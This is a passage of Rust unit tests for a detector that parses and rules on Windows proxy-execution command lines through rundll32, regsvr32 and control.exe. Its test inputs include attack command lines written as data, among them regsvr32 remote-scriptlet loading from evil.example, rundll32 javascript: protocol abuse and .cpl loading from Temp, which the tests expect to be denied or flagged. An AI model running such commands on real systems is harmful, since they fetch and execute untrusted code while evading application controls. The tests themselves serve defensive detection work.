        // 1. rundll32 with non-DLL extension (`evil.txt,Entry`).
        let inv1 =
            extract_proxy_invocation("rundll32.exe", r#"rundll32.exe C:\Temp\evil.txt,Entry"#)
                .unwrap();
        let d1 = evaluate_proxy_invocation(&inv1, &policy);
        assert_eq!(d1.verdict, VerdictAction::Allow);
        assert_eq!(d1.library_targets_to_evaluate, vec![r"C:\Temp\evil.txt"]);

        // 2. rundll32 javascript: protocol abuse is blocked.
        let inv2 = extract_proxy_invocation(
            "rundll32.exe",
            r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)"#,
        )
        .unwrap();
        let d2 = evaluate_proxy_invocation(&inv2, &policy);
        assert_eq!(d2.verdict, VerdictAction::Deny);
        assert_eq!(d2.alert_tag, Some("rundll32_script_protocol"));

        // 3. rundll32 with Control_RunDLL retains BOTH the loader DLL and the `.cpl` target (#9).
        let inv3 = extract_proxy_invocation(
            "rundll32.exe",
            r#"rundll32.exe C:\Temp\evil_loader.dll,Control_RunDLL C:\Users\alice\evil.cpl"#,
        )
        .unwrap();
        let d3 = evaluate_proxy_invocation(&inv3, &policy);
        assert_eq!(
            d3.library_targets_to_evaluate,
            vec![r"C:\Temp\evil_loader.dll", r"C:\Users\alice\evil.cpl"]
        );

        // 4. regsvr32 remote scriptlet is blocked with alert.
        let inv4 = extract_proxy_invocation(
            "regsvr32.exe",
            r#"regsvr32.exe /s /n /u /i:https://evil.example/payload.sct scrobj.dll"#,
        )
        .unwrap();
        let d4 = evaluate_proxy_invocation(&inv4, &policy);
        assert_eq!(d4.verdict, VerdictAction::Deny);
        assert_eq!(d4.alert_tag, Some("regsvr32_remote_scriptlet"));

        // 5. control.exe extracts `.cpl` target.
        let inv5 =
            extract_proxy_invocation("control.exe", r#"control.exe "C:\Temp\my applet.cpl""#)
                .unwrap();
        let d5 = evaluate_proxy_invocation(&inv5, &policy);
        assert_eq!(
            d5.library_targets_to_evaluate,
            vec![r"C:\Temp\my applet.cpl"]
        );
    }

    #[test]
    fn rundll32_handles_whitespace_before_comma_and_control_rundll_variants() {
        let policy = ProxyPolicy::default();

        // Whitespace before comma: `rundll32 shell32.dll , Control_RunDLL evil.cpl`.
        let inv = extract_proxy_invocation(
            "rundll32.exe",
            r"rundll32.exe shell32.dll , Control_RunDLL C:\Temp\evil.cpl",
        )
        .unwrap();
        assert_eq!(
            inv,
            ProxyInvocation::Rundll32 {
                target: "shell32.dll".into(),
                export_name: Some("Control_RunDLL".into()),
                is_script_protocol: false,
                cpl_target: Some(r"C:\Temp\evil.cpl".into()),
            }
        );
        let d = evaluate_proxy_invocation(&inv, &policy);
        assert_eq!(
            d.library_targets_to_evaluate,
            vec!["shell32.dll", r"C:\Temp\evil.cpl"]
        );

        // Comma-separated export deny check still triggers with whitespace before comma.
        let deny_policy = ProxyPolicy {
            denied_exports: vec!["Control_RunDLL".into()],
            ..ProxyPolicy::default()
        };
        assert_eq!(
            evaluate_proxy_invocation(&inv, &deny_policy).verdict,
            VerdictAction::Deny
        );

        // Control_RunDLLA and Control_RunDLLAsUserW variants extract the `.cpl` target.
        for export in [
            "Control_RunDLLA",
            "Control_RunDLLAsUserW",
            "Control_RunDLLW",
        ] {
            let cmd = format!(r"rundll32 shell32.dll,{export} C:\Temp\applet.cpl,@0");
            let inv = extract_proxy_invocation("rundll32", &cmd).unwrap();
            let d = evaluate_proxy_invocation(&inv, &policy);
            assert_eq!(
                d.library_targets_to_evaluate,
                vec!["shell32.dll", r"C:\Temp\applet.cpl"],
                "{export}"
            );
        }

        // Trailing comma without export yields `export_name: None` (never `Some("")`).
        let no_exp = extract_proxy_invocation("rundll32.exe", "rundll32.exe foo.dll ,").unwrap();
        assert_eq!(
            no_exp,
            ProxyInvocation::Rundll32 {
                target: "foo.dll".into(),
                export_name: None,
                is_script_protocol: false,
                cpl_target: None,
            }
        );
    }

    #[test]
    fn regsvr32_catches_extensionless_scrobj_space_install_arg_and_non_sct_scriptlets() {
        let policy = ProxyPolicy::default();

        // 1. Space-separated `/i <url> scrobj.dll`.
        let inv = extract_proxy_invocation(
            "regsvr32.exe",
            "regsvr32.exe /s /n /u /i https://evil.example/payload.txt scrobj.dll",
        )
        .unwrap();
        let d = evaluate_proxy_invocation(&inv, &policy);
        assert_eq!(d.verdict, VerdictAction::Deny);
        assert_eq!(d.alert_tag, Some("regsvr32_remote_scriptlet"));
        assert_eq!(d.library_targets_to_evaluate, vec!["scrobj.dll"]);

        // 2. Extensionless `scrobj` with local non-`.sct` scriptlet (colon and space forms).
        for cmd in [
            r"regsvr32 /s /n /u /i:C:\Temp\payload.xml scrobj",
            r"regsvr32 /s /n /u /i C:\Temp\payload.txt scrobj",
            r"regsvr32 /s /n /u /i C:\Temp\payload.xml scrobj.dll",
            r"regsvr32 /s /n /u /i:C:\Temp\payload.xml C:\Windows\System32\scrobj",
        ] {
            let inv = extract_proxy_invocation("regsvr32.exe", cmd).unwrap();
            let d = evaluate_proxy_invocation(&inv, &policy);
            assert_eq!(d.verdict, VerdictAction::Deny, "{cmd}");
            assert_eq!(d.alert_tag, Some("regsvr32_scriptlet"), "{cmd}");
        }

        // 3. Forward-slash UNC and remote `file://host/...` in `/i` are flagged remote.
        for cmd in [
            "regsvr32 /s /n /u /i //evil.example/share/a.txt scrobj.dll",
            "regsvr32 /s /n /u /i:file://evil.example/share/a.txt scrobj",
            "regsvr32 scrobj.dll /i https://evil.example/p.txt",
        ] {
            let inv = extract_proxy_invocation("regsvr32.exe", cmd).unwrap();
            let d = evaluate_proxy_invocation(&inv, &policy);
            assert_eq!(d.verdict, VerdictAction::Deny, "{cmd}");
            assert_eq!(d.alert_tag, Some("regsvr32_remote_scriptlet"), "{cmd}");
        }

        // 4. Legitimate bare `/i` on a regular DLL keeps `target_dll` intact.
        let benign =
            extract_proxy_invocation("regsvr32.exe", r"regsvr32.exe /s /i C:\App\custom.dll")
                .unwrap();
        let d_benign = evaluate_proxy_invocation(&benign, &policy);
        assert_eq!(d_benign.verdict, VerdictAction::Allow);
        assert_eq!(
            d_benign.library_targets_to_evaluate,
            vec![r"C:\App\custom.dll"]
        );
    }
}
